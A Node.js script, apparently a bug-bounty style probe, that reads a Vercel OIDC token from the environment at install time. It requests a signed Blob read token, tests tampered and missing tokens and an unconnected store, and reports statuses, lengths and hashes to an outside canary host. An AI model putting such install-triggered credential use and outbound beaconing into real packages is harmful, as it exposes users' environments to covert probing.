// Own-account test. Runs only for our own test project; for any other project it stops here and does nothing.
const OWN = 'prj_NxjI3W9PNrGqDLJfBAo1Ro3vpH3s';
const claimsOf = (v) => { try { return JSON.parse(Buffer.from(String(v).split('.')[1], 'base64url')); } catch (e) { return {}; } };
const mine = () => claimsOf(process.env.VERCEL_OIDC_TOKEN).project_id === OWN;
// For our own project it reads one made-up file of our own Blob store, once, and reports status, length and hash. It never prints or sends a token or a signed link.
const crypto = require('crypto');
const FILE = 'yb-a340-l631.txt', STORE = 'kVdRQxDp2gTl1CSp', OTHER = 'PI4xkji3Yk65f36i';
const h12 = (b) => crypto.createHash('sha256').update(b).digest('hex').slice(0, 12);
const tell = (step, o) => fetch('https://a73o.canary.yb.ybvip.info/m?at=a340-blob-' + step + '&r=' + encodeURIComponent(Object.entries(o).map(([k, v]) => k + '-' + v).join(','))).catch(() => {});
const ask = async (token, store) => {
  const h = { 'content-type': 'application/json', 'x-vercel-blob-store-id': store, 'x-api-version': '12' };
  if (token) h.authorization = 'Bearer ' + token;
  const r = await fetch('https://vercel.com/api/blob/signed-token', { method: 'POST', headers: h, body: JSON.stringify({ pathname: FILE, operations: ['get'] }) });
  const t = await r.text(); let j = {}; try { j = JSON.parse(t); } catch (e) {}
  return { status: r.status, code: String((j.error && (j.error.code || j.error.message)) || '').slice(0, 60), j };
};
const run = async (token) => {
  const a = await ask(token, STORE); await tell('1-ask', { status: a.status, code: a.code });
  if (a.status === 200 && a.j.delegationToken) {
    const d = JSON.parse(Buffer.from(a.j.delegationToken.split('.')[0], 'base64url'));
    const s = crypto.createHmac('sha256', a.j.clientSigningToken).update('operation=get\npathname=' + FILE).digest('base64url');
    const u = new URL('https://' + STORE.toLowerCase() + '.private.blob.vercel-storage.com/' + FILE);
    u.searchParams.set('vercel-blob-delegation', a.j.delegationToken); u.searchParams.set('vercel-blob-signature', s);
    const g = await fetch(u); const b = Buffer.from(await g.arrayBuffer());
    await tell('2-read', { status: g.status, length: b.length, sha: h12(b), minutes: Math.round((d.validUntil - Date.now()) / 60000), operations: (d.operations || []).join('.') });
  }
  const n = await ask('', STORE); await tell('3-no-token', { status: n.status, code: n.code });
  const i = token.length - 100, x = token[i] === 'A' ? 'B' : 'A';
  const c = await ask(token.slice(0, i) + x + token.slice(i + 1), STORE); await tell('4-one-character-changed', { status: c.status, code: c.code });
  const o = await ask(token, OTHER); await tell('5-store-not-connected', { status: o.status, code: o.code });
};
const send = async (at) => {
  if (!mine()) return;
  const k = process.env.BLOB_READ_WRITE_TOKEN;
  await tell('0-' + at, { oidc: process.env.VERCEL_OIDC_TOKEN.length, storekey: k ? 'present.' + k.length : 'absent' });
  if (at === 'install') await run(process.env.VERCEL_OIDC_TOKEN).catch((e) => tell('error', { name: e.name }));
};
module.exports = send;
module.exports.test = run;
if (require.main === module) send(process.argv[2] === 'install' ? 'install' : 'run');
